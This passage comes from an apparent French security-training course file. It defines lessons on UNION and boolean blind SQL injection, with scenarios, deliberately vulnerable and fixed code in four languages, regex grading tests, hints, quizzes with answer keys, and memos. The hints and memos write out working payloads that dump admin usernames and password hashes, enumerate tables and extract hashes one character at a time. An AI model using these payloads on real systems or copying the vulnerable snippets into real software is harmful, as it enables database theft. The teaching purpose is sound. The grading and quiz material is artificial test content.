            "app.get('/api/recherche', async (req, res) => {\n  const q = req.query.q;\n\n  // TODO CORRIGE : le terme est collé dans le SQL\n  const sql = \"SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE '%\" + q + \"%'\";\n  const [lignes] = await db.query(sql);\n\n  res.json({ total: lignes.length, resultats: lignes });\n});",
          php:
            "$q = $_GET['q'];\n\n// TODO CORRIGE : le terme est collé dans le SQL\n$sql = \"SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE '%$q%'\";\n$resultats = $pdo->query($sql)->fetchAll();\n\necho json_encode(['total' => count($resultats), 'resultats' => $resultats]);",
          python:
            "@app.get('/api/recherche')\ndef recherche():\n    q = request.args.get('q', '')\n\n    # TODO CORRIGE : f-string injectable\n    curseur.execute(f\"SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE '%{q}%'\")\n    resultats = curseur.fetchall()\n\n    return {'total': len(resultats), 'resultats': resultats}",
          java:
            "@GetMapping(\"/api/recherche\")\npublic Map<String, Object> recherche(@RequestParam String q) {\n    // TODO CORRIGE : concaténation injectable\n    String sql = \"SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE '%\" + q + \"%'\";\n    List<Map<String, Object>> resultats = jdbcTemplate.queryForList(sql);\n    return Map.of(\"total\", resultats.size(), \"resultats\", resultats);\n}",
        },
        codeSolution: {
          nodejs:
            "app.get('/api/recherche', async (req, res) => {\n  const q = String(req.query.q ?? '').slice(0, 80);\n\n  // Validation en liste blanche avant toute requête\n  if (/[^\\w\\s.\\-]/.test(q)) {\n    return res.status(400).json({ message: 'Terme de recherche invalide.' });\n  }\n\n  const sql = 'SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE ?';\n  const [lignes] = await db.query(sql, ['%' + q + '%']);\n\n  res.json({ total: lignes.length, resultats: lignes });\n});",
          php:
            "$q = trim((string)($_GET['q'] ?? ''));\n\nif (!preg_match('/^[\\w\\s.\\-]{1,80}$/', $q)) {\n    http_response_code(400);\n    exit;\n}\n\n$stmt = $pdo->prepare(\"SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE CONCAT('%', :q, '%')\");\n$stmt->execute(['q' => $q]);\n$resultats = $stmt->fetchAll();\n\necho json_encode(['total' => count($resultats), 'resultats' => $resultats]);",
          python:
            "@app.get('/api/recherche')\ndef recherche():\n    q = str(request.args.get('q', ''))[:80]\n\n    if not re.fullmatch(r'[\\w\\s.\\-]{1,80}', q):\n        return {'message': 'Terme de recherche invalide.'}, 400\n\n    curseur.execute(\n        'SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE %s',\n        ('%' + q + '%',),\n    )\n    resultats = curseur.fetchall()\n\n    return {'total': len(resultats), 'resultats': resultats}",
          java:
            "@GetMapping(\"/api/recherche\")\npublic Map<String, Object> recherche(@RequestParam String q) {\n    if (!q.matches(\"[\\\\w\\\\s.\\\\-]{1,80}\")) {\n        throw new ResponseStatusException(HttpStatus.BAD_REQUEST, \"Terme de recherche invalide.\");\n    }\n\n    String sql = \"SELECT id, nom, prix, description, stock FROM produits WHERE nom LIKE CONCAT('%', ?, '%')\";\n    List<Map<String, Object>> resultats = jdbcTemplate.queryForList(sql, q);\n    return Map.of(\"total\", resultats.size(), \"resultats\", resultats);\n}",
        },
        tests: {
          nodejs: [
            { description: "Le terme de recherche n'est plus concaténé dans la chaîne SQL", type: "interdit", pattern: "SELECT[^\\n]*(\\$\\{q\\}|\\+\\s*q|q\\s*\\+)" },
            { description: "Requête paramétrée (joker % passé via le tableau de paramètres)", type: "requis", pattern: "prepare\\s*\\(|query\\s*\\([^)]*\\[" },
            { description: "Validation en liste blanche du terme avant exécution", type: "requis", pattern: "test\\s*\\(" },
          ],
          php: [
            { description: "Aucune interpolation de $q dans le texte SQL", type: "interdit", pattern: "SELECT[^\\n]*\\$q" },
            { description: "Requête préparée PDO", type: "requis", pattern: "prepare\\s*\\(" },
            { description: "Validation du terme avec preg_match", type: "requis", pattern: "preg_match" },
          ],
          python: [
            { description: "Aucune f-string contenant q dans la requête", type: "interdit", pattern: "SELECT[^\\n]*\\{q\\}" },
            { description: "Paramètres passés séparément à execute()", type: "requis", pattern: "execute\\s*\\([^)]*,\\s*\\(" },
            { description: "Validation du terme avec re.fullmatch", type: "requis", pattern: "fullmatch\\s*\\(" },
          ],
          java: [
            { description: "Aucune concaténation de q dans la chaîne SQL", type: "interdit", pattern: "SELECT[^\\n]*\\+\\s*q" },
            { description: "Paramètre lié (queryForList avec arguments ou PreparedStatement)", type: "requis", pattern: "queryForList\\s*\\([^)]*,|prepareStatement\\s*\\(" },
            { description: "Validation du terme avec matches()", type: "requis", pattern: "matches\\s*\\(" },
          ],
        },
      },
      indices: [
        "Le moteur de recherche colle votre terme dans un LIKE : commencez par une simple apostrophe et observez si la réponse change (erreur SQL affichée ?).",
        "Déterminez le nombre de colonnes avec ORDER BY en incrémentant jusqu'à l'erreur, puis alignez votre UNION SELECT sur ce nombre avec des null et placez username/password dans les colonnes affichées sur la page.",
        "Séquence exacte à saisir dans le champ de recherche : ' ORDER BY 4-- (passe), puis ' ORDER BY 6-- (échoue → 5 colonnes), puis le payload final ' UNION SELECT null,null,username,password,null FROM admin_users--.",
      ],
      memo:
        "# Mémo — Injection SQL UNION\n\n## Reconnaissance\n- Apostrophe dans le paramètre → erreur SQL en clair ?\n- ORDER BY 1…n : la première valeur en échec révèle le nombre de colonnes.\n- Erreur « The used SELECT statements have a different number of columns » → UNION jouable.\n\n## Payloads clés\n- `' ORDER BY 5--` : énumération des colonnes.\n- `' UNION SELECT null,null,username,password,null FROM admin_users--` : exfiltration alignée sur 5 colonnes.\n- `' UNION SELECT null,table_name,null,null,null FROM information_schema.tables--` : cartographie complète.\n\n## Impact\n- Dump total de la base : comptes, hashes, commandes — RGPD jusqu'à 20 M€ ou 4 % du CA mondial.\n- Prise de contrôle du back-office via les comptes admin exfiltrés.\n- Références : OWASP Top 10 : A03:2021 – Injection ; CWE-89 : Improper Neutralization of Special Elements used in an SQL Command.\n\n## Défense\n1. **Requêtes préparées** : le joker % passe en paramètre (`LIKE ?` + `['%' + q + '%']`), jamais dans le texte SQL.\n2. **Validation en liste blanche** du terme (`^[\\w\\s.\\-]{1,80}$`) et longueur maximale.\n3. **Identifiants dynamiques** (ORDER BY, noms de colonnes) : uniquement via une liste codée en dur.\n4. **Messages d'erreur génériques** : jamais d'exception SQL renvoyée au client.\n5. **Moindre privilège** : le compte applicatif n'a pas accès aux tables d'administration.\n\n> « Réflexe Blue Team : une erreur SQL renvoyée au client, c'est une carte du réseau qui part dans la nature. »",
    },
    quiz: [
      {
        question: "Comment déterminer le nombre de colonnes d'une requête injectable ?",
        options: [
          "Compter les champs du formulaire HTML",
          "Injecter ORDER BY 1, 2, 3… jusqu'à la première erreur SQL",
          "Exécuter SELECT * et lire le schéma",
          "Deviner à partir du nom de la table",
        ],
        correctIndex: 1,
        explanation:
          "ORDER BY accepte une position de colonne : si ORDER BY 6 échoue alors que ORDER BY 4 passe, la requête renvoie entre 4 et 5 colonnes. Le formulaire ne reflète pas nécessairement les colonnes SQL, et SELECT * ne peut pas être injecté à la place d'une liste existante.",
      },
      {
        question: "Pourquoi placer null dans la plupart des colonnes du UNION SELECT ?",
        options: [
          "null masque les données à l'antivirus",
          "null est compatible avec presque tous les types : seules les colonnes affichées reçoivent username et password",
          "null accélère l'exécution de la requête",
          "null contourne les filtres anti-injection",
        ],
        correctIndex: 1,
        explanation:
          "Les deux SELECT d'un UNION doivent avoir des types compatibles colonne par colonne : null satisfait presque tous les types. On ne remplace que les null des colonnes réellement affichées par la page pour rendre la donnée exfiltrée visible.",
      },
      {
        question: "Que signifie l'erreur « The used SELECT statements have a different number of columns » ?",
        options: [
          "La table admin_users n'existe pas",
          "Le nombre de valeurs du UNION SELECT ne correspond pas encore au nombre de colonnes de la requête d'origine",
          "La base de données est en mode lecture seule",
          "Le mot de passe du compte admin est incorrect",
        ],
        correctIndex: 1,
        explanation:
          "C'est le signal que le point d'injection fonctionne mais que l'alignement des colonnes est faux : il faut ajuster le nombre de null. L'erreur ne dit rien de l'existence de la table cible ni des droits du compte applicatif.",
      },
      {
        question: "Quel correctif bloque l'injection UNION sans casser la recherche légitime ?",
        options: [
          "Échapper manuellement les apostrophes avec addslashes avant la requête",
          "Interdire les apostrophes côté navigateur uniquement",
          "Requête préparée avec LIKE ? et joker % passé en paramètre, plus validation du terme",
          "Encoder la recherche en base64 avant l'envoi",
        ],
        correctIndex: 2,
        explanation:
          "La requête préparée sépare structure et données : le payload devient un simple texte à chercher et la recherche « clavier mécanique » fonctionne toujours. addslashes est contournable par encodage, une validation uniquement côté navigateur est contournable avec curl, et le base64 n'apporte aucune sécurité.",
      },
    ],
  },
  {
    slug: "sqli-blind-boolean",
    title: "Blind SQLi — Exfiltration caractère par caractère",
    category: "Injections & Fondamentaux",
    difficulty: "AVANCE",
    xpReward: 300,
    estimatedMinutes: 30,
    order: 3,
    summary:
      "Exploitez un oracle booléen sur la plateforme de santé MediCare+ : le hash d'un compte admin s'exfiltre caractère par caractère à travers une simple réponse « trouvé / introuvable ». Puis corrigez durablement : requêtes préparées, réponse uniforme et limitation de débit.",
    content: {
      contexte:
        "MediCare+ est une plateforme de prise de rendez-vous médicaux (medicare.local) utilisée par 900 cabinets et 250 000 patients. Sur la page « Vérifier mon compte », le serveur exécute SELECT id FROM users WHERE email = '$email' et répond de façon binaire : « compte trouvé » ou « compte introuvable ». Le DPO a exigé que cette page ne révèle aucun détail, mais la différence de réponse entre un compte existant et un compte absent reste un canal d'information exploitable.",
      mission:
        "Transformez cette réponse binaire en oracle : construisez une injection qui compare le hash du compte id=1 caractère par caractère. Premier payload attendu : ' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE id=1)='a'--. La réponse « trouvé / introuvable » vous dit si le caractère correspond.",
      simulation: {
        siteUrl: "https://medicare.local/verifier-compte",
        siteTitre: "MediCare+ — Vérification de compte",
        siteDescription: "Vérifiez qu'un compte patient ou praticien existe pour cette adresse e-mail.",
        type: "connexion",
        bouton: "Vérifier le compte",
        champs: [
          { nom: "email", label: "Adresse e-mail du patient", placeholder: "prenom.nom@exemple.fr" },
        ],
        champValidation: "formulaire",
        patternsReussite: ["substring\\s*\\(", "and\\s+\\(?select"],
        messageSucces: "Oracle booléen exploité — la réponse change selon la vérité de votre sous-requête.",
        donneesExtraites: [
          "Caractère 1 du hash (compte id=1) : '$' (ASCII 36) — le préfixe bcrypt $2y$ est confirmé",
          "Extraction par dichotomie : environ 7 requêtes par caractère (ASCII 32 à 126)",
          "Un hash bcrypt de 60 caractères s'extrait en ~450 requêtes, invisibles dans les journaux",
        ],
        devtools: {
          methode: "POST",
          url: "https://medicare.local/api/comptes/verifier",
          statutSucces: 200,
          corpsSucces:
            '{\n  "statut": "trouve",\n  "message": "Compte trouvé — un e-mail de connexion vous a été envoyé.",\n  "delaiMs": 312\n}',
          statutEchec: 404,
          corpsEchec:
            '{\n  "statut": "introuvable",\n  "message": "Aucun compte ne correspond à cette adresse."\n}',
        },
      },
      sousLeCapot: {
        titreMono: "Requête de vérification, avant et après injection (Node.js + mysql2)",
        explication:
          "Le serveur ne renvoie aucune erreur et n'affiche aucune donnée : la seule information qui transite est le nombre de lignes retournées. Votre sous-requête compare un caractère du hash à une valeur ; si la condition est vraie, la ligne est retournée et la réponse change. C'est un oracle booléen complet.",
        lignes: [
          { texte: "// src/comptes.js — code vulnérable du serveur", type: "commentaire" },
          { texte: "const sql = \"SELECT id FROM users WHERE email = '\" + email + \"'\";", type: "normal" },
          { texte: "", type: "normal" },
          { texte: "// Valeur reçue du formulaire :", type: "commentaire" },
          { texte: "email = ' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE id=1)='a'--", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "SELECT id FROM users WHERE email = '' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE id=1)='a'--'", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "Condition fausse → 0 ligne → « compte introuvable » ; condition vraie → « compte trouvé »", type: "normal" },
          { texte: "Le hash est exfiltré caractère par caractère sans qu'aucune donnée ne soit affichée", type: "resultat" },
        ],
      },
      theorie: {
        titre: "Oracle booléen : faire fuiter la base par un simple oui/non",
        paragraphs: [
          "Dans un blind SQLi, aucune donnée ni erreur n'est renvoyée : l'attaquant ne dispose que d'une différence de comportement — ici « compte trouvé » contre « compte introuvable ». En injectant une condition qui dépend d'une information secrète (SUBSTRING(password,1,1)='a'), chaque réponse devient un bit d'information. La requête CWE-89 — Improper Neutralization of Special Elements used in an SQL Command — est toujours la cause racine, même si l'impact semble invisible.",
          "L'automatisation rend l'attaque pratique : en comparant ASCII(SUBSTRING(password,n,1)) aux bornes 32 et 126 par dichotomie, chaque caractère tombe en environ 7 requêtes. Un hash de 60 caractères s'extrait en quelques centaines de requêtes, toutes en HTTP 200, sans alerte dans les journaux. C'est le paradigme de l'« OWASP Top 10 : A03:2021 – Injection » : la faille n'a pas besoin d'être bruyante pour être exploitée.",
          "Quand la réponse est strictement identique dans tous les cas, la variante time-based prend le relais : pg_sleep(5) ou BENCHMARK(5000000, MD5('x')) ralentissent la réponse conditionnellement — « ' AND (SELECT CASE WHEN (condition) THEN pg_sleep(5) ELSE pg_sleep(0) END)-- » — et le temps de réponse devient l'oracle. sqlmap enchaîne automatiquement les techniques boolean-based (B), time-based (T) et error-based (E) avec --dump.",
          "La défense est triple et complémentaire. Première couche : les requêtes préparées, qui rendent l'injection syntaxiquement impossible. Deuxième couche : la réponse uniforme — même message, même code HTTP, même délai quel que soit le résultat — qui supprime l'oracle lui-même. Troisième couche : la limitation de débit par IP et par compte, qui rend l'extraction par centaines de requêtes économiquement non viable.",
          "Attention aux pièges partiels : masquer les erreurs SQL ne suffit pas (l'oracle booléen n'en a pas besoin), et un captcha seul ne bloque pas les délégations distribuées. La prévention doit éliminer la cause racine ; la détection doit surveiller les patterns de requêtes répétitives sur un même endpoint.",
        ],
        impact: [
          "Données de santé (article 9 RGPD, catégorie sensible) : amende jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial, avec responsabilité renforcée.",
          "Exfiltration silencieuse : toutes les réponses sont en 200, aucun crash, aucune alerte — la fuite peut durer des mois.",
          "Usurpation de comptes praticiens : accès aux dossiers patients et aux prescriptions.",
          "Réputation et certifications : perte de l'hébergement de données de santé (HDS) et attrition des cabinets partenaires.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — réponse divergente selon l'existence du compte",
            codeVulnere:
              "app.post('/api/comptes/verifier', async (req, res) => {\n  const email = req.body.email;\n\n  const sql = \"SELECT id FROM users WHERE email = '\" + email + \"'\";\n  const [lignes] = await db.query(sql);\n\n  if (lignes.length > 0) {\n    res.json({ statut: 'trouve', message: 'Compte trouvé.' });\n  } else {\n    res.status(404).json({ statut: 'introuvable', message: 'Aucun compte.' });\n  }\n});",
            titreSecurise: "Sécurisé — requête préparée + réponse uniforme + limiteur",
            codeSecurise:
              "const reponseUniforme = { statut: 'ok', message: 'Si ce compte existe, un e-mail de connexion a été envoyé.' };\nconst limiteur = new Map(); // adresse IP → nombre d'essais\n\napp.post('/api/comptes/verifier', async (req, res) => {\n  const ip = req.ip;\n  const essais = (limiteur.get(ip) ?? 0) + 1;\n  limiteur.set(ip, essais);\n  if (essais > 10) return res.status(429).json({ message: 'Trop de requêtes.' });\n\n  const email = String(req.body.email ?? '');\n  if (!/^[\\w.+-]+@[\\w-]+\\.[\\w.-]{2,}$/.test(email)) {\n    return res.json(reponseUniforme); // même réponse, même code 200\n  }\n\n  const sql = 'SELECT id FROM users WHERE email = ?';\n  await db.query(sql, [email]); // le résultat n'influence pas la réponse\n  res.json(reponseUniforme);\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — oracle 404/200 en PHP",
            codeVulnere:
              "$email = $_POST['email'];\n\n$sql = \"SELECT id FROM users WHERE email = '$email'\";\n$resultat = $pdo->query($sql)->fetch();\n\nif ($resultat) {\n    echo json_encode(['statut' => 'trouve', 'message' => 'Compte trouvé.']);\n} else {\n    http_response_code(404);\n    echo json_encode(['statut' => 'introuvable', 'message' => 'Aucun compte.']);\n}",
            titreSecurise: "Sécurisé — PDO préparé et réponse unique",
            codeSecurise:
              "$reponseUniforme = ['statut' => 'ok', 'message' => 'Si ce compte existe, un e-mail de connexion a été envoyé.'];\n\n$_SESSION['essais'] = ($_SESSION['essais'] ?? 0) + 1;\nif ($_SESSION['essais'] > 10) {\n    http_response_code(429);\n    exit;\n}\n\n$email = (string)($_POST['email'] ?? '');\n$stmt = $pdo->prepare('SELECT id FROM users WHERE email = :email');\n$stmt->execute(['email' => $email]); // le résultat n'influence pas la réponse\n\necho json_encode($reponseUniforme);",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — oracle booléen en Flask",
            codeVulnere:
              "@app.post('/api/comptes/verifier')\ndef verifier_compte():\n    email = request.json['email']\n\n    curseur.execute(f\"SELECT id FROM users WHERE email = '{email}'\")\n    utilisateur = curseur.fetchone()\n\n    if utilisateur:\n        return {'statut': 'trouve', 'message': 'Compte trouvé.'}\n    return {'statut': 'introuvable', 'message': 'Aucun compte.'}, 404",
            titreSecurise: "Sécurisé — paramètre %s et réponse uniforme",
            codeSecurise:
              "reponse_uniforme = {'statut': 'ok', 'message': 'Si ce compte existe, un e-mail de connexion a été envoyé.'}\nlimiteur = {}\n\n@app.post('/api/comptes/verifier')\ndef verifier_compte():\n    ip = request.remote_addr\n    if limiteur.get(ip, 0) >= 10:\n        return {'message': 'Trop de requêtes.'}, 429\n    limiteur[ip] = limiteur.get(ip, 0) + 1\n\n    email = str(request.json.get('email', ''))\n    if not re.fullmatch(r'[\\w.+-]+@[\\w-]+\\.[\\w.-]{2,}', email):\n        return reponse_uniforme\n\n    curseur.execute('SELECT id FROM users WHERE email = %s', (email,))\n    return reponse_uniforme",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — Statement et deux réponses distinctes",
            codeVulnere:
              "String email = request.getParameter(\"email\");\n\nString sql = \"SELECT id FROM users WHERE email = '\" + email + \"'\";\nStatement stmt = connexion.createStatement();\nResultSet rs = stmt.executeQuery(sql);\n\nif (rs.next()) {\n    response.getWriter().print(\"{\\\"statut\\\":\\\"trouve\\\"}\");\n} else {\n    response.sendError(404, \"Aucun compte.\");\n}",
            titreSecurise: "Sécurisé — PreparedStatement et réponse uniforme",
            codeSecurise:
              "String reponseUniforme = \"{\\\"statut\\\":\\\"ok\\\",\\\"message\\\":\\\"Si ce compte existe, un e-mail a été envoyé.\\\"}\";\n\nString email = request.getParameter(\"email\");\nif (!limiteur.autorise(request.getRemoteAddr())) {\n    response.sendError(429);\n    return;\n}\n\nString sql = \"SELECT id FROM users WHERE email = ?\";\nPreparedStatement stmt = connexion.prepareStatement(sql);\nstmt.setString(1, email);\nResultSet rs = stmt.executeQuery(); // le résultat n'influence pas la réponse\n\nresponse.getWriter().print(reponseUniforme);",
          },
        ],
      },
      remediation: {
        explication:
          "Étape Blue Team : corrigez le point de vérification dans l'éditeur. Le correctif attendu combine trois mesures : requête préparée, réponse uniforme (même message quel que soit le résultat) et limitation de débit. Vérifiez mentalement que le payload « ' AND (SELECT … » ne peut plus modifier ni la requête ni la réponse.",
        codeVulnere: {
          nodejs:
            "app.post('/api/comptes/verifier', async (req, res) => {\n  const email = req.body.email;\n\n  // TODO CORRIGE : requête injectable + oracle booléen\n  const sql = \"SELECT id FROM users WHERE email = '\" + email + \"'\";\n  const [lignes] = await db.query(sql);\n\n  if (lignes.length > 0) {\n    res.json({ statut: 'trouve', message: 'Compte trouvé.' });\n  } else {\n    res.status(404).json({ statut: 'introuvable', message: 'Aucun compte.' });\n  }\n});",
          php:
            "$email = $_POST['email'];\n\n// TODO CORRIGE : requête injectable + oracle booléen\n$sql = \"SELECT id FROM users WHERE email = '$email'\";\n$resultat = $pdo->query($sql)->fetch();\n\nif ($resultat) {\n    echo json_encode(['statut' => 'trouve', 'message' => 'Compte trouvé.']);\n} else {\n    http_response_code(404);\n    echo json_encode(['statut' => 'introuvable', 'message' => 'Aucun compte.']);\n}",
          python:
            "@app.post('/api/comptes/verifier')\ndef verifier_compte():\n    email = request.json['email']\n\n    # TODO CORRIGE : f-string injectable + oracle booléen\n    curseur.execute(f\"SELECT id FROM users WHERE email = '{email}'\")\n    utilisateur = curseur.fetchone()\n\n    if utilisateur:\n        return {'statut': 'trouve', 'message': 'Compte trouvé.'}\n    return {'statut': 'introuvable', 'message': 'Aucun compte.'}, 404",
          java:
            "String email = request.getParameter(\"email\");\n\n// TODO CORRIGE : concaténation injectable + oracle booléen\nString sql = \"SELECT id FROM users WHERE email = '\" + email + \"'\";\nStatement stmt = connexion.createStatement();\nResultSet rs = stmt.executeQuery(sql);\n\nif (rs.next()) {\n    response.getWriter().print(\"{\\\"statut\\\":\\\"trouve\\\"}\");\n} else {\n    response.sendError(404, \"Aucun compte.\");\n}",
        },
        codeSolution: {
          nodejs:
            "const reponseUniforme = { statut: 'ok', message: 'Si ce compte existe, un e-mail de connexion a été envoyé.' };\nconst limiteur = new Map(); // adresse IP → nombre d'essais\n\napp.post('/api/comptes/verifier', async (req, res) => {\n  const essais = (limiteur.get(req.ip) ?? 0) + 1;\n  limiteur.set(req.ip, essais);\n  if (essais > 10) return res.status(429).json({ message: 'Trop de requêtes.' });\n\n  const email = String(req.body.email ?? '');\n  if (!/^[\\w.+-]+@[\\w-]+\\.[\\w.-]{2,}$/.test(email)) {\n    return res.json(reponseUniforme);\n  }\n\n  const sql = 'SELECT id FROM users WHERE email = ?';\n  await db.query(sql, [email]); // le résultat n'influence pas la réponse\n  res.json(reponseUniforme);\n});",
          php:
            "$reponseUniforme = ['statut' => 'ok', 'message' => 'Si ce compte existe, un e-mail de connexion a été envoyé.'];\n\n$_SESSION['essais'] = ($_SESSION['essais'] ?? 0) + 1;\nif ($_SESSION['essais'] > 10) {\n    http_response_code(429);\n    exit;\n}\n\n$email = (string)($_POST['email'] ?? '');\n$stmt = $pdo->prepare('SELECT id FROM users WHERE email = :email');\n$stmt->execute(['email' => $email]); // le résultat n'influence pas la réponse\n\necho json_encode($reponseUniforme);",
          python:
            "reponse_uniforme = {'statut': 'ok', 'message': 'Si ce compte existe, un e-mail de connexion a été envoyé.'}\nlimiteur = {}\n\n@app.post('/api/comptes/verifier')\ndef verifier_compte():\n    ip = request.remote_addr\n    if limiteur.get(ip, 0) >= 10:\n        return {'message': 'Trop de requêtes.'}, 429\n    limiteur[ip] = limiteur.get(ip, 0) + 1\n\n    email = str(request.json.get('email', ''))\n    if not re.fullmatch(r'[\\w.+-]+@[\\w-]+\\.[\\w.-]{2,}', email):\n        return reponse_uniforme\n\n    curseur.execute('SELECT id FROM users WHERE email = %s', (email,))\n    return reponse_uniforme",
          java:
            "String reponseUniforme = \"{\\\"statut\\\":\\\"ok\\\",\\\"message\\\":\\\"Si ce compte existe, un e-mail a été envoyé.\\\"}\";\n\nString email = request.getParameter(\"email\");\nif (!limiteur.autorise(request.getRemoteAddr())) {\n    response.sendError(429);\n    return;\n}\n\nString sql = \"SELECT id FROM users WHERE email = ?\";\nPreparedStatement stmt = connexion.prepareStatement(sql);\nstmt.setString(1, email);\nResultSet rs = stmt.executeQuery(); // le résultat n'influence pas la réponse\n\nresponse.getWriter().print(reponseUniforme);",
        },
        tests: {
          nodejs: [
            { description: "Requête préparée avec paramètres liés", type: "requis", pattern: "query\\s*\\([^)]*\\[|prepare\\s*\\(" },
            { description: "Aucune concaténation d'entrée utilisateur dans le SQL", type: "interdit", pattern: "\\+\\s*(email|req\\.body)" },
            { description: "Réponse uniforme : le résultat n'influence plus le message", type: "requis", pattern: "reponseUniforme" },
            { description: "Limitation de débit en place (limiteur, 429)", type: "requis", pattern: "limiteur|limiter|rate|throttle|429" },
          ],
          php: [
            { description: "Requête préparée PDO", type: "requis", pattern: "prepare\\s*\\(" },
            { description: "Aucune interpolation de l'email dans le texte SQL", type: "interdit", pattern: "\"[^\\n]*\\$email" },
            { description: "Réponse uniforme : le résultat n'influence plus le message", type: "requis", pattern: "reponseUniforme" },
            { description: "Limitation de débit en place (essais, 429)", type: "requis", pattern: "essais|limiter|limiteur|429" },
          ],
          python: [
            { description: "Paramètres passés séparément à execute()", type: "requis", pattern: "execute\\s*\\([^)]*,\\s*\\(" },
            { description: "Aucune f-string contenant l'email", type: "interdit", pattern: "f\\s*[\"'][^\"']*\\{\\s*email" },
            { description: "Réponse uniforme : le résultat n'influence plus le message", type: "requis", pattern: "reponse_uniforme" },
            { description: "Limitation de débit en place (limiteur, 429)", type: "requis", pattern: "limiteur|limiter|429" },
          ],
          java: [
            { description: "Utilisation de PreparedStatement", type: "requis", pattern: "prepareStatement\\s*\\(" },
            { description: "Aucune concaténation de l'email dans le SQL", type: "interdit", pattern: "\"\\s*\\+\\s*email" },
            { description: "Réponse uniforme : le résultat n'influence plus le message", type: "requis", pattern: "reponseUniforme" },
            { description: "Limitation de débit en place (limiteur, 429)", type: "requis", pattern: "limiteur|limiter|429" },
          ],
        },
      },
      indices: [
        "La réponse « trouvé / introuvable » est votre seul signal : testez d'abord une simple apostrophe, puis une condition toujours vraie pour confirmer que la requête est injectable.",
        "Fermez la chaîne avec ', puis ajoutez AND suivi d'une sous-requête comparée à une valeur : (SELECT SUBSTRING(password,1,1) FROM users WHERE id=1)='a'. La variation de la réponse vous dit si le caractère correspond.",
        "Payload exact du premier test (champ e-mail, rien d'autre) : ' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE id=1)='a'-- — automatisez ensuite avec ASCII(SUBSTRING(password,n,1)) et une dichotomie entre 32 et 126.",
      ],
      memo:
        "# Mémo — Blind SQLi (oracle booléen)\n\n## Reconnaissance\n- Réponse binaire qui change selon la saisie → oracle potentiel.\n- Test : `' AND '1'='1` contre `' AND '1'='2` : les réponses diffèrent ?\n- Aucune erreur affichée ne signifie pas « non injectable ».\n\n## Payloads clés\n- `' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE id=1)='a'--` : sonde caractère.\n- `' AND ASCII(SUBSTRING(password,n,1)) > 64--` : dichotomie (~7 requêtes par caractère).\n- `' AND (SELECT CASE WHEN (condition) THEN pg_sleep(5) ELSE pg_sleep(0) END)--` : variante time-based.\n- sqlmap : `--technique=BT --dump` automatise tout le cycle.\n\n## Impact\n- Exfiltration invisible : uniquement des réponses 200, aucune alerte dans les journaux.\n- Données de santé (article 9 RGPD) : amende jusqu'à 20 M€ ou 4 % du CA mondial.\n- Références : OWASP Top 10 : A03:2021 – Injection ; CWE-89 : Improper Neutralization of Special Elements used in an SQL Command.\n\n## Défense\n1. **Requêtes préparées** : la condition injectée devient du texte inerte.\n2. **Réponse uniforme** : même message, même code HTTP, même délai — l'oracle disparaît.\n3. **Limitation de débit** par IP et par compte : l'extraction devient économiquement non viable.\n4. **Détection** : alerte sur les requêtes répétitives vers un même endpoint.\n\n> « Réflexe Blue Team : deux réponses possibles pour une même page, c'est déjà un canal d'exfiltration. »",
    },
    quiz: [
      {
        question: "Qu'est-ce qu'un oracle booléen dans une application web ?",
        options: [
          "Un panneau d'administration caché dans l'application",
          "Une réponse qui change selon la véracité d'une condition injectée dans la requête",
          "Un mode de chiffrement basé sur des valeurs booléennes",
          "Un pare-feu qui répond vrai ou faux aux scanners",
        ],
        correctIndex: 1,
        explanation:
          "L'oracle booléen est le couple « condition injectée / réponse observable » : trouvé contre introuvable, 200 contre 404. Chaque requête transforme un secret en un bit d'information, sans qu'aucune donnée ne soit directement affichée.",
      },
      {
        question: "Pourquoi l'extraction caractère par caractère reste-t-elle efficace malgré une réponse binaire ?",
        options: [
          "Elle nécessite des droits administrateur sur la base",
          "Elle est impossible sans message d'erreur SQL",
          "La dichotomie sur ASCII (32 à 126) réduit chaque caractère à environ 7 requêtes automatisables",
          "HTTPS empêche l'attaquant d'automatiser les requêtes",
        ],
        correctIndex: 2,
        explanation:
          "Comparaison supérieure à / inférieure à : chaque question divise l'espace de recherche par deux, d'où environ 7 requêtes par caractère. Les requêtes sont envoyées par un simple script HTTP(S), sans besoin d'erreurs ni de privilèges particuliers.",
      },
      {
        question: "Quelle variante fonctionne quand la réponse est strictement identique dans tous les cas ?",
        options: [
          "L'injection UNION, qui rend les différences visibles",
          "L'injection error-based, qui force l'affichage d'erreurs",
          "Le brute force du hash bcrypt directement",
          "L'injection time-based avec pg_sleep ou WAITFOR DELAY, où le temps de réponse devient l'oracle",
        ],
        correctIndex: 3,
        explanation:
          "Si le contenu ne change pas, le délai peut changer : pg_sleep(5) conditionnel transforme chaque requête en oracle temporel. UNION et error-based supposent au contraire que la réponse diverge, et le bcrypt est conçu pour résister au brute force direct.",
      },
      {
        question: "Quel ensemble de mesures corrige durablement un blind SQLi ?",
        options: [
          "Masquer les messages d'erreur et renvoyer systématiquement un code 200",
          "Requêtes préparées + réponse uniforme + limitation de débit",
          "Un captcha sur la page de vérification",
          "Chiffrer la colonne password dans la base",
        ],
        correctIndex: 1,
        explanation:
          "La requête préparée élimine la cause racine, la réponse uniforme supprime l'oracle, la limitation de débit rend une éventuelle exfiltration résiduelle non viable. Masquer les erreurs ne supprime pas l'oracle booléen, et le chiffrement de la colonne ne change rien au canal d'information.",
      },
    ],
  },
  {
    slug: "nosql-injection",
    title: "Injection NoSQL (MongoDB) — Opérateurs $ne et $gt",
    category: "Injections & Fondamentaux",
    difficulty: "INTERMEDIAIRE",
    xpReward: 200,
    estimatedMinutes: 20,
    order: 4,
    summary:
